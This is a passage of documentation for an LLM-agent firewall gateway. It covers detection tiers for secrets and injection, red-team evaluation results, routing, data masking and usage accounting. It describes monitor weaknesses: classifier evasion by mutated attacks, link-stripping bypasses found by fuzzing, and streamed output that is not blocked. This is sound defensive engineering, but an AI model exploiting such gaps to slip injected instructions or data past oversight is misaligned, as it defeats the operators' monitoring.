- **Shadow mode is per tenant, not per tool or per rule,** and shadows the built-in guard rails (above).
- **No MCP sync button** (`fw mcp sync` is still the command line), **no model upload or training
  from the console** (artifacts come from `fw model calibrate`), no visual rule editor (a text box
  plus templates), no way to edit the extra invariants or the built-in guard rails from the console,
  and no cross-tenant view (a key sees its own tenant).
- **Testing.** The API is covered by end-to-end tests (`crates/fw-gateway/tests/console_e2e.rs`) and
  the first-partner flow was run in a real Chromium with `console/walkthrough.py`. The walkthrough
  is not part of CI, and was run in Chromium only. In that browser run these buttons were not
  clicked: approve and deny in the inbox, roll back, model activation, and reading tool arguments.
  The API behind each is covered by the end-to-end tests (the inbox by the M6 approval tests). No
  accessibility audit beyond labels and focus styles. The policy **Check** runs the full analysis and
  takes seconds; that was measured only in debug builds.

To try it: `fw bundle init` / `fw bundle build` / `fw bundle activate` with a console grant, run the
gateway, open `/console`. To replay the walkthrough, start the demo
(`FW_TEST_DATABASE_URL=... cargo test -p fw-gateway --test console_e2e -- --ignored serve_demo --nocapture`)
and run `python3 console/walkthrough.py`.

## Detection (M3)

Every event is inspected before the policy decides, in two tiers; detection never decides itself,
it produces facts the Cedar policies read (`context.scores.*`, `context.data_classes`).

- **Tier 0, patterns** (microseconds): about 35 built-in rules for secrets (cloud keys, private keys,
  tokens, JWTs, with validators such as Luhn, IBAN and entropy checks), PII, injection phrases and
  exfiltration phrases. Text is also scanned after decoding (URL and base64 up to two levels, hex and rot13,
  Unicode folding of homoglyphs and zero-width characters), with matches mapped back to the original text.
  Findings are labels and spans only, never the matched text. Per-tenant overrides:
  `fw detect patterns-set --tenant T --file overrides.json` (disable rules, add rules, allow-list known test
  values); `fw detect scan` checks text offline. `fw detect timeout-set --tenant T --ms N` (or **Detection**
  in the console) gives a tenant its own classifier time limit. `fw dlp register --tenant T --name report --file doc.txt` registers a document: the text is
  hashed, never stored (keyed word-shingle hashes under a sealed per-tenant key); `fw dlp list` and `fw dlp remove` manage
  the sets, and the gateway records which registered documents a request matches.
- **Tier 1, classifier** (optional): scores injection, exfiltration and harmful-instruction intent per
  512-token window (64 overlap, at most 32 windows: head, tail and evenly spaced), max-pooled.
  Backends: HTTP (any service that speaks the small contract in `models/README.md`) or ONNX in
  process (`cargo build -p fw-gateway --features onnx`, plus `ORT_DYLIB_PATH`).
  If the classifier times out or errors (`FW_CLASSIFIER_FAIL=closed`, the default), a request that
  offers tools is refused with `503 content_not_checked` and can be sent again; any other goes on with
  the event counted as maximally suspicious, so no tool call passes on it. `open` falls back to tier 0
  alone. The `gateway-classifier` image carries a small prompt-injection model
  ([`cpu-classifier.md`](cpu-classifier.md)).
- **Thresholds are calibrated, not guessed**: `fw model calibrate` runs Learn-then-Test on a held-out set
  and stores a per-head threshold with a statement of the guarantee. A head that cannot be certified
  gets no threshold (the detector then uses 0.5 and the report says so).
- **What carries over inside a request:** facts accumulate across the messages of one request, so an
  injection found in a tool result still counts when the model's next tool call is decided. Facts that
  outlive a request (session taint) arrive with M4.
- **Limits you should know about:** streamed text has already reached the client when it is scanned, so
  for streaming requests output is detected and recorded, not blocked; use non-streaming requests where
  output must be withheld. Tool-call arguments are scanned for secrets (JSON string values), not scored by
  the classifier.

## Evaluation and hardening (M9)

What was built and run (details and numbers in [`eval/README.md`](../eval/README.md)):

- **`eval/` and `crates/fw-eval`**: a four-way harness (no firewall, static policy only, classifier only,
  combined) over 44 attack and 48 benign scripted scenarios, an adaptive red-team loop (ten mutations,
  several rounds), a load test (1, 8 and 32 sessions per core, p50/p99 and per-stage histograms), and a
  classifier scan. **Every number is synthetic**: the model is scripted, and the scenarios, mutations and
  rules share an author. In the last run the combined configuration stopped all 44 attacks and completed
  54% of the benign tasks with nobody approving; the classifier alone was evaded by 9 of 32 mutated
  variants after five rounds, and the static rules were not. The baseline classifier is a stand-in with a
  31% false-positive rate on benign text, not a production model.
- **An AgentDojo adapter** (`eval/external/`), plumbing-tested against the mock model only.
- **Adversarial tests** for every item in the plan's list (cross-turn and memory-borne injection, parallel
  calls, retries, stale and replayed approvals, encoded secrets, window and chunk splits, tool description
  changes, Postgres outage, slow commits), mapped in [`docs/adversarial-coverage.md`](adversarial-coverage.md);
  seeded randomized tests for the adapters, SSE decoder, scanner and Cedar context building.
- **Threat-model review with fixes** ([`docs/threat-model.md`](threat-model.md)): no redirects from a
  provider, URL and credential-variable checks for model and MCP endpoints (`FW_UPSTREAM_KEY_<NAME>`,
  optional `FW_UPSTREAM_DENY_PRIVATE`), log-injection cleaning, a partition grant removed (migration
  0014), a withdrawal record for audit commits that time out, and hex/rot13 decoding in tier 0. The backup
  drill also found that the gateway never finished a SIGTERM shutdown; fixed.
- **Install, upgrade and backup/restore guides** ([`docs/install.md`](install.md),
  [`docs/upgrade.md`](upgrade.md), [`docs/backup-restore.md`](backup-restore.md)). The restore was
  verified for real by `deploy/backup-restore-drill.sh`: dump, restore into a fresh cluster, same chain
  head, `fw audit verify` against the pinned key, chain continued by a gateway on the restored copy, and a
  tampered copy detected.

**What was not done, and what was not measured:**

- AgentDojo, InjecAgent and the Foundation's suites were **not run** through the gateway with a real model;
  InjecAgent and the Foundation's suites have only a runbook. The four-way "run and written up" exit
  criterion is not met.
- **No reference-hardware latency.** The load numbers are from a 2-core container shared with the load
  generator and Postgres; they are not the p50 < 3 ms / p99 < 10 ms criterion. They suggest the cost is
  dominated by Postgres round trips per request (session open and save), which is unmeasured on real
  hardware.
- The classifier in these numbers is a stand-in. The packaged model ([`cpu-classifier.md`](cpu-classifier.md)) has
  its own measurements and is not calibrated on real traffic.
- Coverage-guided fuzzing: `cargo fuzz` targets in [`fuzz/`](../fuzz/README.md) for link stripping, the SSE
  decoder and stream filter, the OpenAI and Anthropic adapters, canonical arguments, policy facets, tier-0
  detection and MCP tool lists, each run for a minute in CI. Their first runs found link-stripping
  bypasses (URLs after `_`, a foreign URL nested in an allowed one, content parts outside `text`,
  streamed text stripped less than whole text)
  and an empty URL host in policy facets, all fixed. The gateway's own stream code is not a fuzz target.
- The threat-model review is by the author; there is no independent review, no container scan, and no
  KMS. `cargo audit` runs in CI on every change, `fw keys rotate` re-seals stored credentials under a new
  master key, and the gateway and the forward proxy terminate TLS themselves when `FW_TLS_CERT` and
  `FW_TLS_KEY` are set (no client certificates).
- The Docker Compose install was run end to end on 2026-12-18 (see [`install.md`](install.md)); the
  bare-metal path was run through the drill.
- The **design-partner rollout was not performed**; [`docs/design-partner-rollout.md`](design-partner-rollout.md)
  is a runbook only. No partner agent has run through the gateway.

## Model routing and outbound data rules (M10, M11, partly built)

- **Trust classes.** Every provider declares `self_hosted`, `private` or `public` (existing ones are
  `public`; changing a provider's URL in the console resets it). It is a declaration, not a
  measurement, and it is what outbound data rules decide on.
- **Several backends per model.** A model's own provider is its primary backend; extra backends are
  added in the console's Routing drawer. Strategies: `priority`, `weighted`, `least_latency`
  (this gateway's moving average), `cost` (declared prices). They only order the backends you listed.
  Failover happens on connection errors, timeouts, an open breaker and any 5xx (429 if enabled),
  never after the first byte; a single-backend model behaves exactly as before. The breaker is per
  backend. Every request gets a `model_route` audit record naming each attempt.
- **Anthropic backends.** A provider of kind `anthropic` serves OpenAI-shaped clients: requests are
  translated to Messages and answers (whole or streamed, tool use included) back, so tool calls are
  held and decided as usual. Anything that cannot be translated exactly (images, `n`,
  `response_format`, unknown fields) is refused with `untranslatable_request`, never sent with parts
  dropped. A client-facing `/v1/messages` endpoint is not built.
- **Outbound data rules (`send_to_model`, schema v4).** Before routing, the whole request body,
  history included, is scanned; each backend is then a Cedar decision with its trust class. The
  built-in rules mask secrets for anything not self-hosted, mask personal data for public providers,
  and keep images and files (which cannot be scanned) inside. A masked request is decided again with
  what is left; something that cannot be located to mask (an encoded secret) keeps the request from
  that backend. Backends needing no masking are preferred. If every backend is refused, the catalog's
  fallback model (if any, and if the caller may use it) is tried and the client gets `x-fw-rerouted`;
  otherwise `403 outbound_data_blocked`. Masked requests carry `x-fw-dlp-redacted: <n>`. Each request
  gets a `send_to_model` record with classes and counts, never values. Bundles built before v4 do not
  decide outbound data; rebuild and activate one to switch it on. Fingerprints of registered
  documents, dictionaries, reversible tokens and outbound approvals are not built yet.

## Usage and cost attribution (M16)

- **What is counted.** One row per call to a model provider (each failover attempt included) and per
  MCP tool call, in `usage_events`: API key, person, teams, session, client address, user agent, model,
  backend, trust class, tokens in / out / cached / cache writes / reasoning, cost, tags, tool calls
  proposed and blocked. Rows are written in batches off the request path; a full queue or failed write
  drops rows and counts them (`fw_usage_dropped_total`). It is a ledger, not the audit chain.
- **Tokens.** As the provider reported them. On streams the gateway asks for usage itself
  (`stream_options.include_usage`) and removes that chunk again if the client did not ask; turn this
  off per provider for servers that reject the option. With nothing reported (a client that hangs up
  mid-stream, a server without usage) the row is `estimated` (about four characters a token) and every
  total says how much is estimated.
- **Cost.** From the tenant's own prices, USD per 1M tokens: a backend's or model's price, else the
  provider's default (for a self-hosted provider, an internal rate). Cached input has its own price,
  else it is charged as input. The prices used are stored on the row, so changing a price never moves
  history; unpriced use shows tokens and no cost.
- **Tags.** Admins tag API keys (`fw keys tag`, or the console's Usage settings). Clients may add
  `X-FW-Tags: env=prod,ticket=OPS-7` for names (and values) the tenant's tag policy allows; a key tag
  wins over a client tag of the same name, and dropped tags are named in `x-fw-tags-dropped`.
- **Client address.** The connection's peer, or, from a proxy listed in `FW_TRUSTED_PROXIES`, the
  right-most untrusted address in `Forwarded` / `X-Forwarded-For`. Per tenant it can be kept whole,
  truncated (IPv4 /24, IPv6 /48) or not kept.
- **Seeing it.** The console's Usage page and `fw usage report` group by key, team, model, provider,
  trust, tool or tag; grouping or filtering by API key, person or address, and downloading rows, needs the
  payload role and is recorded (`usage_viewed`). Rows are kept 90 days by default (`fw usage prune`,
  run by the compose maintenance service).

```sh
fw usage pricing --tenant demo --provider default --in 2.5 --out 10   # USD per 1M tokens
fw keys tag --tenant demo --key alice --set team=search --set env=prod
fw usage settings-set --tenant demo --allow-tag 'env=prod|dev' --allow-tag ticket --ip-mode truncate
fw usage report --tenant demo --window 7d --group-by tag:team
```

Also built: the hourly rollup that long windows read, usage as an export-sink source, and tokens and
cost in the metrics panel. Not built yet: setting a cached-input price on extra backends from the
console or CLI (the column exists), more than one currency, and a separate permission for usage
detail.

